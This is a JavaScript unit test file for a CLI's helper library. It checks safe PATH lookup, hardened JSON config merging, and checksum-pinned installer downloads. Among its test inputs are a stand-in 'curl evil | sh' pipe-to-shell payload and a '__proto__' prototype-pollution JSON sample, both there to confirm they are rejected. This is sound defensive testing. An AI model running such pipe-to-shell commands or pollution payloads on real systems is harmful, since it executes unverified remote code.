'use strict';
// Unit tests for bin/lib (audit D-01, D-04, D-07). Run: node --test tests/js
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

const lib = path.join(__dirname, '..', '..', 'bin', 'lib');
const { findExecutable, needsShell, safePythonPath } = require(path.join(lib, 'exec.js'));
const { ConfigError, mergeJsonFile } = require(path.join(lib, 'config.js'));
const brInstall = require(path.join(lib, 'br-install.js'));

function tmp() { return fs.mkdtempSync(path.join(os.tmpdir(), 'l4-js-')); }

test('findExecutable skips relative and empty PATH entries', () => {
  const dir = tmp();
  const exe = path.join(dir, 'tool');
  fs.writeFileSync(exe, '#!/bin/sh\n', { mode: 0o755 });
  const prev = process.cwd();
  process.chdir(dir);
  try {
    assert.strictEqual(findExecutable('tool', { PATH: '.:' }, 'linux'), null);
    assert.strictEqual(findExecutable('tool', { PATH: ':.:rel' }, 'linux'), null);
    assert.strictEqual(findExecutable('tool', { PATH: `.:${dir}` }, 'linux'), exe);
  } finally { process.chdir(prev); }
});

test('findExecutable needs the execute bit', () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'tool'), 'x', { mode: 0o644 });
  assert.strictEqual(findExecutable('tool', { PATH: dir }, 'linux'), null);
});

test('safePythonPath drops relative and empty entries', () => {
  assert.strictEqual(safePythonPath(':/a:.:b:/c:', 'linux'), '/a:/c');
  assert.strictEqual(safePythonPath('', 'linux'), '');
  assert.strictEqual(safePythonPath(undefined, 'linux'), '');
  assert.strictEqual(safePythonPath('C:\\a;.;;rel', 'win32'), 'C:\\a');
});

test('needsShell flags .cmd and .bat on Windows only', () => {
  assert.ok(needsShell('C:\\x\\claude.CMD', 'win32'));
  assert.ok(needsShell('C:\\x\\a.bat', 'win32'));
  assert.ok(!needsShell('C:\\x\\claude.exe', 'win32'));
  assert.ok(!needsShell('/x/claude.cmd', 'linux'));
});

test('mergeJsonFile refuses data it would have to overwrite', () => {
  const dir = tmp();
  const patch = { mcpServers: { 'beads-village': { command: 'npx' } } };
  for (const body of ['[]', '"s"', '{"mcpServers": []}', '{"mcpServers": "x"}', '{bad', '// c\n{}']) {
    const f = path.join(dir, 'c.json');
    fs.writeFileSync(f, body);
    assert.throws(() => mergeJsonFile(f, patch), ConfigError, body);
    assert.strictEqual(fs.readFileSync(f, 'utf8'), body);
    assert.deepStrictEqual(fs.readdirSync(dir), ['c.json']);
  }
});

test('mergeJsonFile accepts empty file and BOM, skips a no-op write', () => {
  const dir = tmp();
  const patch = { a: { b: 1 } };
  const f = path.join(dir, 'c.json');
  fs.writeFileSync(f, '');
  assert.ok(mergeJsonFile(f, patch).changed);
  fs.writeFileSync(f, '\uFEFF{"x": 1}');
  mergeJsonFile(f, patch);
  assert.deepStrictEqual(JSON.parse(fs.readFileSync(f, 'utf8')), { x: 1, a: { b: 1 } });
  const again = mergeJsonFile(f, patch);
  assert.strictEqual(again.changed, false);
  assert.strictEqual(again.backup, null);
});

test('mergeJsonFile refuses a directory and a broken symlink', () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, 'd'));
  assert.throws(() => mergeJsonFile(path.join(dir, 'd'), { a: 1 }), ConfigError);
  fs.symlinkSync(path.join(dir, 'missing'), path.join(dir, 'l'));
  assert.throws(() => mergeJsonFile(path.join(dir, 'l'), { a: 1 }), ConfigError);
  assert.ok(!fs.existsSync(path.join(dir, 'missing')));
});

test('mergeJsonFile does not pollute prototypes from a hostile file', () => {
  const dir = tmp();
  const f = path.join(dir, 'c.json');
  fs.writeFileSync(f, '{"__proto__": {"polluted": true}, "mcpServers": {}}');
  mergeJsonFile(f, { mcpServers: { x: { y: 1 } } });
  assert.strictEqual({}.polluted, undefined);
});

test('fetchVerified returns the bytes only when the sha256 matches', async () => {
  const body = Buffer.from('echo hi\n');
  const sum = require('crypto').createHash('sha256').update(body).digest('hex');
  assert.strictEqual(await brInstall.fetchVerified('https://x/y', sum, async () => body), body);
  await assert.rejects(brInstall.fetchVerified('https://x/y', '0'.repeat(64), async () => body), /checksum mismatch/);
});

test('installWithScript never runs a script that fails the pinned checksum', async () => {
  const dir = tmp();
  const marker = path.join(dir, 'ran');
  const bash = path.join(dir, 'bash');
  fs.writeFileSync(bash, `#!/bin/sh\ntouch '${marker}'\n`, { mode: 0o755 });
  await assert.rejects(
    brInstall.installWithScript({ bash, fetch: async () => Buffer.from('curl evil | sh\n') }),
    /checksum mismatch/);
  assert.ok(!fs.existsSync(marker));
});

test('fetchBuffer refuses plain http', async () => {
  await assert.rejects(brInstall.fetchBuffer('http://example.com/x'), /https/);
});

test('pins are well-formed and the installer URL is a commit, not a branch', () => {
  assert.match(brInstall.BR_COMMIT, /^[0-9a-f]{40}$/);
  assert.match(brInstall.BR_INSTALLER_SHA256, /^[0-9a-f]{64}$/);
  assert.ok(brInstall.BR_INSTALLER_URL.includes(brInstall.BR_COMMIT));
  assert.ok(brInstall.CARGO_ARGS.includes('--locked') && brInstall.CARGO_ARGS.includes('--rev'));
  assert.ok(brInstall.INSTALLER_FLAGS.includes('--no-gum'));
  assert.ok(!brInstall.INSTALLER_FLAGS.includes('--easy-mode'));
});
